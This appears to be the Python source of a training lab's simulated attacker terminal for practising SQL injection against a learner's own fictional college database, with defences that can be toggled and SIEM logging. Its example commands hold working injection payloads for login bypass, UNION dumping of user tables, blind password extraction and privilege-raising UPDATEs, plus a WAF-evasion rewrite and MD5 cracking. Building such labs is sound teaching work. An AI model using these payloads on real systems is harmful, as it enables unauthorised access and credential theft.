"""The attacker's terminal for the SQL injection lab. One typed line in, lines of output out. Everything it does runs against the person's own lab database through the
same `attempt` as the web form, so a command and a click are the same attack, and the SIEM sees both."""
import re
import shlex
from urllib.parse import unquote_plus

from . import sqli
from .sqli import DEFENCES, HACKED, SqliError, WORDLIST

SURFACE_OF = {"/signin": "login", "/shop/search": "union", "/fees/receipt": "blind", "/profile/email": "update"}
COMMANDS = ["help", "targets", "curl", "sqlmap", "blind", "md5", "crack", "db", "defences", "defence", "whoami", "clear", "history"]
EXAMPLES = {
    "login": ['curl -i /signin -d "username=asha.rao&password=welcome123"', "curl /signin -d \"username='&password=x\"", "curl /signin -d \"username=admin' --&password=x\"",
              "curl /signin -d \"username=admin' OR 'a'='a&password=x\"", "db show users"],
    "union": ['curl "/shop/search?q=notebook"', "curl \"/shop/search?q='\"", "curl \"/shop/search?q=x' ORDER BY 4 --\"",
              "curl \"/shop/search?q=x' UNION SELECT id, username, password, email FROM users --\"", 'sqlmap -u "/shop/search?q=x" --dump -T users', "crack e6e061838856bf47e1de730719fb2609", "md5 welcome123"],
    "blind": ['curl "/fees/receipt?no=R-1001"', "curl \"/fees/receipt?no=R-1001' AND 1=1 --\"", "curl \"/fees/receipt?no=R-1001' AND 1=2 --\"",
              "curl \"/fees/receipt?no=R-1001' AND substr((SELECT password FROM users WHERE username='admin'),1,1)='e' --\"", "blind"],
    "update": ["curl /profile/email -d \"email=a@b.co', role='admin' WHERE username='asha.rao' --\"", "curl /profile/email -d \"email=a@b.co', role='admin' --\"", f"curl /profile/email -d \"email=a@b.co', password='{HACKED}' WHERE username='admin' --\"",
               'curl /signin -d "username=admin&password=hacked123"', "db show users", "db set users 3 role staff"],
}
HELP = [
    ("targets", "list the pages of the demonstration site you can attack"),
    ("curl [-i] <path> [-d 'a=b&c=d']", "send a request, like the real tool. A GET carries its values in the address: curl \"/shop/search?q=...\""),
    ("sqlmap -u <url> [--dump -T users]", "automate the UNION attack on the search page: probe, count columns, list tables, dump a table"),
    ("blind", "automate the yes/no extraction against the receipt checker"),
    ("md5 <text>    crack <hash>", "make an MD5 value (to set a password through an injected UPDATE) or try the short word list on one"),
    ("db tables | show <table> | set <table> <id> <col> <value> | add user <name> <pw> [role] | del <table> <id> | reset", "edit the victim's database yourself, as its administrator would"),
    ("defences | defence on|off <name> | defence none", "see or change the defences in place. Names: " + ", ".join(DEFENCES)),
    ("whoami    history    clear", "the usual"),
]


def _L(t: str, tone: str = "") -> dict:
    return {"t": t, "tone": tone}


def fields_from(raw: str, ids: list) -> dict:
    """a=1&b=x&y -> {a: "1", b: "x&y"}: a value runs until the next known field name, so a payload may contain & and = freely."""
    out = {i: "" for i in ids}
    marks = [(m.start(), m.end(), m.group(2)) for m in re.finditer(r"(^|&)(" + "|".join(map(re.escape, ids)) + r")=", raw)]
    for n, (_s, e, name) in enumerate(marks):
        v = raw[e: marks[n + 1][0] if n + 1 < len(marks) else len(raw)]
        out[name] = unquote_plus(v) if re.search(r"%[0-9A-Fa-f]{2}", v) else v
    return out


def _body(res: dict) -> list:
    if res.get("error"):
        return [_L(res["error"], "warn" if res["status"] < 500 else "crit")]
    s = res["surface"]
    if s == "login":
        return [_L(f"Welcome, {res['signed_in']['username']} ({res['signed_in']['role']})", "ok")] if res["signed_in"] else [_L("Invalid username or password.")]
    if s == "receipt":
        return [_L("Receipt found.", "ok")] if res["found"] else [_L("No such receipt.")]
    if s == "profile":
        return [_L("Profile updated.", "ok")]
    if not res["rows"]:
        return [_L("No products found.")]
    extra = res.get("extra") or [False] * len(res["rows"])
    return [_L(" | ".join(str(x) for x in r), "crit" if extra[i] else "") for i, r in enumerate(res["rows"])]


def _request(kit: str, fields: dict, on: list, who: str, verbose: bool = False) -> tuple:
    res = sqli.attempt(kit, fields, on, who)
    sqli.feed(res, who)
    pre = []
    if verbose:
        pre = [_L(f"> {res['request']}", "dim")] + [_L(f"> {k}: {v}", "dim") for k, v in res["fields"].items() if k != "password"] + [_L(f"< HTTP/1.1 {res['status']}", "dim"), _L("", "dim")]
    return res, pre + _body(res)


def _evade(text: str) -> str:
    """What a tamper script does: swap the comment style and put comments between words, which a signature list written for the usual spelling does not match."""
    return re.sub(r"--\s*$", "/*", re.sub(r"(?i)union\s+select", "UNION/**/SELECT", text))


def _sqlmap(url: str, table: str, on: list, who: str) -> tuple:
    path = re.sub(r"^https?://[^/]+", "", url).partition("?")[0]
    if SURFACE_OF.get(path) != "union":
        return None, [_L("[CRITICAL] this lab's sqlmap only knows the UNION technique, on /shop/search. For the others use curl, or `blind`.", "crit")]
    out = [_L(t, "dim") for t in ("        ___", "       __H__", " ___ ___[']_____ ___ ___  {lab edition}", "|_ -| . [']     | .'| . |", "|___|_  [.]_|_|_|__,|  _|", "      |_|V...       |_|")] + [_L("")]
    state = {"last": None, "tamper": False}

    def go(payload: str) -> dict:
        res = sqli.attempt("union", {"q": payload}, on, who)
        sqli.feed(res, who)
        state["last"] = res
        return res

    def ask(payload: str) -> dict:
        res = go(_evade(payload) if state["tamper"] else payload)
        if res["blocked_by"] == "waf" and not state["tamper"]:
            state["tamper"] = True
            out.append(_L("[WARNING] something dropped the request. Trying tamper scripts 'space2comment' and 'comment'", "warn"))
            res = go(_evade(payload))
        return res

    out.append(_L(f"[INFO] testing connection to the target URL {path}"))
    probe = ask("'")
    if probe["blocked_by"] or (probe["outcome"] == "normal" and not probe["error"]):
        out += [_L("[WARNING] GET parameter 'q' does not seem to be injectable" + (f" ({probe['blocked_by']} stopped the probe)" if probe["blocked_by"] else ""), "warn"),
                _L("[CRITICAL] all tested parameters do not appear to be injectable.", "crit")]
        return state["last"], out
    out.append(_L("[INFO] GET parameter 'q' appears to be injectable" + (": the database answered with an error" if probe["error"] else ""), "ok"))
    n = 0
    for k in range(1, 10):
        if ask(f"x' ORDER BY {k} --")["outcome"] == "error":
            break
        n = k
    out.append(_L(f"[INFO] ORDER BY technique: the query selects {n} columns", "ok"))
    sel = ", ".join(["1"] * max(n - 2, 0) + ["name", "sql"]) if n >= 2 else "1"
    tabs = ask(f"x' UNION SELECT {sel} FROM sqlite_master WHERE type='table' --") if n >= 2 else None
    if tabs and tabs["blocked_by"] == "least_privilege":
        out += [_L("[WARNING] the database account is not allowed to read the schema or other tables (permission denied)", "warn"), _L("[CRITICAL] nothing beyond the page's own table could be read.", "crit")]
        return state["last"], out
    if tabs and tabs["outcome"] == "leaked":
        names = sorted({str(r[-2]) for r in tabs["rows"]})
        out += [_L(f"[INFO] fetched tables: {', '.join(names)}", "ok"), _L("Database: main"), _L(f"[{len(names)} tables]")]
    if table:
        cols = {"users": ["id", "username", "password", "email"], "products": ["id", "name", "category", "price"], "receipts": ["id", "receipt_no", "student", "amount"]}.get(table)
        if not cols:
            out.append(_L(f"[CRITICAL] unable to retrieve the entries of table '{table}'", "crit"))
            return state["last"], out
        dump = ask(f"x' UNION SELECT {', '.join(cols)} FROM {table} --")
        if dump["outcome"] == "leaked":
            out += [_L(f"Table: {table}  [{len(dump['rows'])} entries]", "ok"), _L(" | ".join(cols), "dim")] + [_L(" | ".join(str(x) for x in r), "crit") for r in dump["rows"]]
            got = [c for c in dump["cracked"] if c.get("plain")]
            if dump["cracked"] and not any(c.get("slow") for c in dump["cracked"]):
                out.append(_L(f"[INFO] recognised {len(dump['cracked'])} MD5 hashes. Cracked with the built-in {len(WORDLIST)}-word list: {len(got)}", "crit" if got else "warn"))
                out += [_L(f"  {c['hash']}  ->  {c['plain']}", "crit") for c in got]
            if any(c.get("slow") for c in dump["cracked"]):
                out.append(_L("[INFO] the password values are salted slow hashes: a word list cannot reverse them", "warn"))
        else:
            out.append(_L("[CRITICAL] nothing came back: the table could not be dumped.", "crit"))
    return state["last"], out


def shell(line: str, on: list, who: str) -> dict:
    """One line typed into the attacker's terminal."""
    out = {"lines": [], "last": None, "defences": None, "records": False}
    line = (line or "").strip()[:700]
    if not line:
        return out
    try:
        parts = shlex.split(line)
    except ValueError as e:
        out["lines"] = [_L(f"parse error: {e}", "warn")]
        return out
    cmd, args = parts[0], parts[1:]
    d = {x for x in on if x in DEFENCES}
    strong = "hashing" in d
    L = out["lines"]
    if cmd == "help":
        L.append(_L("Type a command, or load an example from the list under the terminal and edit it first.", "dim"))
        for a, b in HELP:
            L += [_L(f"  {a}", "ok"), _L(f"      {b}", "dim")]
    elif cmd == "targets":
        L += [_L("GET  /shop/search?q=<text>         the bookshop search (reads products)"), _L("POST /signin  username, password    the student portal sign-in"),
              _L("GET  /fees/receipt?no=<n>           the receipt checker: only says found or not found"), _L("POST /profile/email  email            change my e-mail (you are signed in as asha.rao)")]
    elif cmd == "whoami":
        L.append(_L("attacker@kali (outside the college, 203.0.113.66)"))
    elif cmd == "md5":
        L.append(_L(sqli._weak(" ".join(args))))
    elif cmd == "crack":
        if not args:
            L.append(_L("usage: crack <hash> [<hash> ...]", "warn"))
        for c in sqli._crack([[a] for a in args]):
            L.append(_L(f"{c['hash']}  ->  {c['plain']}" if c.get("plain") else f"{c['hash']}  ->  not in the {len(WORDLIST)}-word list", "crit" if c.get("plain") else "warn"))
    elif cmd in ("defences", "defence"):
        if cmd == "defence":
            act, names = (args[0] if args else ""), args[1:]
            if act == "none":
                d = set()
            elif act in ("on", "off") and names:
                bad = [n for n in names if n not in DEFENCES]
                if bad:
                    L.append(_L(f"unknown defence: {', '.join(bad)}. Names: {', '.join(DEFENCES)}", "warn"))
                    return out
                d = d | set(names) if act == "on" else d - set(names)
            else:
                L.append(_L("usage: defence on|off <name...>   or   defence none", "warn"))
                return out
            out["defences"] = sorted(d)
        L += [_L(f"{'[x]' if n in d else '[ ]'} {n:<16} {v['label']}", "ok" if n in d else "dim") for n, v in DEFENCES.items()]
    elif cmd == "curl":
        data, verbose, url, urlenc = "", False, "", []
        it = iter(args)
        for a in it:
            if a in ("-d", "--data", "--data-raw"):
                data = next(it, "")
            elif a == "--data-urlencode":
                urlenc.append(next(it, ""))
            elif a in ("-i", "-v", "--include", "--verbose"):
                verbose = True
            elif a in ("-X", "--request"):
                next(it, None)
            elif not a.startswith("-") and not url:
                url = a
        path, _, q = re.sub(r"^https?://[^/]+", "", url).partition("?")
        kit = SURFACE_OF.get(path)
        if not kit:
            L.append(_L(f"curl: (22) 404 Not Found: {path or url or '(no address)'}. Try `targets`.", "warn"))
            return out
        ids = [f["id"] for f in sqli.KITS[kit]["fields"]]
        res, lines = _request(kit, fields_from("&".join(x for x in (q, data, "&".join(urlenc)) if x), ids), sorted(d), who, verbose)
        L += lines
        out.update(last=res, records=res["outcome"] == "tampered")
    elif cmd == "sqlmap":
        url, table, it = "", "", iter(args)
        for a in it:
            if a == "-u":
                url = next(it, "")
            elif a == "-T":
                table = next(it, "")
            elif a == "--dump":
                table = table or "users"
        if not url:
            L.append(_L('usage: sqlmap -u "/shop/search?q=x" [--dump -T users]', "warn"))
            return out
        out["last"], lines = _sqlmap(url, table, sorted(d), who)
        L += lines
    elif cmd == "blind":
        b = sqli.blind(sorted(d), who=who)
        sqli.feed_blind(b, who)
        L.append(_L(f"[INFO] {b['requests']} yes/no questions asked against /fees/receipt"))
        L += [_L(f"  {'YES' if s['answer'] else 'no ':<4} {s['payload'][:100]}", "crit" if s["answer"] else "dim") for s in b["steps"][:5]]
        if b["truncated"]:
            L.append(_L(f"  ... and {b['truncated']} more", "dim"))
        L.append(_L(f"[INFO] the admin's password value: {b['recovered']}" if b["recovered"] else "[WARNING] every answer was no: nothing could be learned.", "crit" if b["recovered"] else "warn"))
        L += [_L(f"  {c['hash']}  ->  {c['plain']}" if c["plain"] else "  not in the word list", "crit" if c["plain"] else "warn") for c in b["cracked"]]
    elif cmd == "db":
        L += _db(args, who, strong, out)
    else:
        L.append(_L(f"{cmd}: command not found. Type `help`.", "warn"))
    return out


def _db(args: list, who: str, strong: bool, out: dict) -> list:
    L = [_L("(as the victim's database administrator: this edits the made-up data in your own lab database)", "dim")]
    sub = args[0] if args else ""
    try:
        if sub == "tables":
            L += [_L(f"{t:<10} {len(v['rows'])} rows   columns: {', '.join(v['columns'])}") for t, v in sqli.records(who, strong)["tables"].items()]
        elif sub == "show" and len(args) > 1:
            recs = sqli.records(who, strong)["tables"]
            if args[1] not in recs:
                return [_L(f"no such table: {args[1]}", "warn")]
            L.append(_L(" | ".join(recs[args[1]]["columns"]), "dim"))
            L += [_L(" | ".join(str(x)[:34] for x in r)) for r in recs[args[1]]["rows"]]
        elif sub == "set" and len(args) >= 5:
            sqli.edit(who, strong, "set", args[1], int(args[2]), args[3], " ".join(args[4:]))
            L.append(_L(f"{args[1]} {args[2]}: {args[3]} changed", "ok"))
            out["records"] = True
        elif sub == "add" and len(args) >= 3 and args[1] == "user":
            sqli.edit(who, strong, "add", "users", row={"username": args[2], "password": args[3] if len(args) > 3 else "", "role": args[4] if len(args) > 4 else "student", "full_name": args[2]})
            L.append(_L(f"added user {args[2]}", "ok"))
            out["records"] = True
        elif sub == "add" and len(args) >= 5 and args[1] == "receipt":
            sqli.edit(who, strong, "add", "receipts", row={"receipt_no": args[2], "student": args[3], "amount": args[4]})
            L.append(_L(f"added receipt {args[2]}", "ok"))
            out["records"] = True
        elif sub == "del" and len(args) >= 3:
            sqli.edit(who, strong, "del", args[1], int(args[2]))
            L.append(_L(f"{args[1]} {args[2]} deleted", "ok"))
            out["records"] = True
        elif sub == "reset":
            L.append(_L(sqli.edit(who, strong, "reset", "users")["message"], "ok"))
            out["records"] = True
        else:
            L.append(_L("usage: db tables | db show <table> | db set <table> <id> <column> <value> | db add user <name> <password> [role] | db del <table> <id> | db reset", "warn"))
    except (SqliError, ValueError) as e:
        L.append(_L(f"db: {e}", "warn"))
    return L
